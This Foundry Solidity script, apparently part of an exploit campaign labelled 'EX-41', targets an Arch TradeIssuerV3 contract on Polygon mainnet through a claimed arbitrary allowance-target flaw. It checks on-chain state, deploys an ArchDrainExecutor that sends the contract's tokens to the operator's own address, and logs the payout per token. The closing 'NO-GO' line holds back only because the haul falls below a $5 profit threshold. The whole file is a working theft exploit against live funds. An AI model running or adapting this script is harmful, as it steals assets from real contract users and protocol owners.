// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import "forge-std/Script.sol";
import "forge-std/console2.sol";
import {ArchDrainExecutor, IERC20Like, IChamberGodLike} from "../src/ArchDrainExecutor.sol";

/// @notice Guarded broadcaster for EX-41 (Arch TradeIssuerV3 arbitrary _allowanceTarget, Polygon 137).
/// Reads PRIVATE_KEY (optional; broadcast only) and SENDER from env. RPC_URL is passed by run.sh.
/// Dry-run: forge script script/ArchDrain.s.sol:ArchDrain --rpc-url "$RPC_URL" -vvv
/// Broadcast: only through run.sh/submit.sh (double acknowledgement required; verdict is NO-GO).
contract ArchDrain is Script {
    uint256 internal constant EXPECTED_CHAIN_ID = 137;
    address internal constant CHAMBER_GOD = 0x0C9Aa1e4B4E39DA01b7459607995368E4C38cFEF;
    address internal constant ISSUER_WIZARD = 0x60F56236CD3C1Ac146BD94F2006a1335BaA4c449;
    address internal constant TRADE_ISSUER = 0xdCB99117Ba207b996EE3c49eE6F8c0f1d371867A;
    address internal constant ROUTER = 0x68b3465833fb72A70ecDF485E0e4C7bD8665Fc45;
    address internal constant WEB3 = 0xC4ea087fc2cB3a1D9ff86c676F03abE4F3EE906F;
    address internal constant USDC = 0x3c499c542cEF5E3811e1192ce70d8cC03d5c3359;
    address internal constant WETH = 0x7ceB23fD6bC0adD59E62ac25578270cFf1b9f619;
    bytes32 internal constant EXPECTED_TI_CODEHASH =
        0x56aaf526ecc2e2a4eaea213e4f3341890bc9b1836ffc184ea3ee3f14d86e4d1c;

    function run() external {
        require(block.chainid == EXPECTED_CHAIN_ID, "wrong chain id (need Polygon 137)");
        require(TRADE_ISSUER.codehash == EXPECTED_TI_CODEHASH, "TradeIssuerV3 bytecode changed");
        require(IChamberGodLike(CHAMBER_GOD).isWizard(ISSUER_WIZARD), "IssuerWizard not registered");
        // allowed target check via staticcall to isAllowedTarget(address)
        (bool ok, bytes memory ret) = TRADE_ISSUER.staticcall(abi.encodeWithSignature("isAllowedTarget(address)", ROUTER));
        require(ok && ret.length >= 32 && abi.decode(ret, (bool)), "router not allowed target");

        uint256 web3Before = IERC20Like(WEB3).balanceOf(TRADE_ISSUER);
        uint256 usdcBefore = IERC20Like(USDC).balanceOf(TRADE_ISSUER);
        uint256 wethBefore = IERC20Like(WETH).balanceOf(TRADE_ISSUER);
        require(web3Before > 0, "no WEB3 balance at TradeIssuerV3 (state changed)");
        console2.log("chainid", block.chainid);
        console2.log("TradeIssuerV3", TRADE_ISSUER);
        console2.log("TI_WEB3_before", web3Before);
        console2.log("TI_USDC_before", usdcBefore);
        console2.log("TI_WETH_before", wethBefore);

        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(0));
        address sender = pk != 0 ? vm.addr(pk) : vm.envAddress("SENDER");
        if (pk == 0) {
            // Local dry-run only: ensure the simulated sender can pay deployment gas.
            vm.deal(sender, 10 ether);
            console2.log("dry-run local sender funded with 10 POL (simulation only)", sender);
        } else {
            console2.log("broadcast sender derived from PRIVATE_KEY env", sender);
        }
        address[5] memory track = [WEB3, USDC, 0x2791Bca1f2de4661ED88A30C99A7a9449Aa84174, WETH, 0x1BFD67037B42Cf73acF2047067bd4F2C47D9BfD6];
        uint256[5] memory beforeBal;
        for (uint256 i = 0; i < 5; i++) beforeBal[i] = IERC20Like(track[i]).balanceOf(sender);

        if (pk != 0) {
            vm.startBroadcast(pk);
        } else {
            vm.startBroadcast(sender);
        }
        ArchDrainExecutor executor = new ArchDrainExecutor(payable(sender));
        vm.stopBroadcast();

        console2.log("deployed_executor", address(executor));
        console2.log("payout_WEB3_delta", IERC20Like(track[0]).balanceOf(sender) - beforeBal[0]);
        console2.log("payout_USDC_delta", IERC20Like(track[1]).balanceOf(sender) - beforeBal[1]);
        console2.log("payout_USDCe_delta", IERC20Like(track[2]).balanceOf(sender) - beforeBal[2]);
        console2.log("payout_WETH_delta", IERC20Like(track[3]).balanceOf(sender) - beforeBal[3]);
        console2.log("payout_WBTC_delta", IERC20Like(track[4]).balanceOf(sender) - beforeBal[4]);
        console2.log("NO-GO: gross exit ~$1.75; below $5 campaign threshold. Do not broadcast for profit.");
    }
}
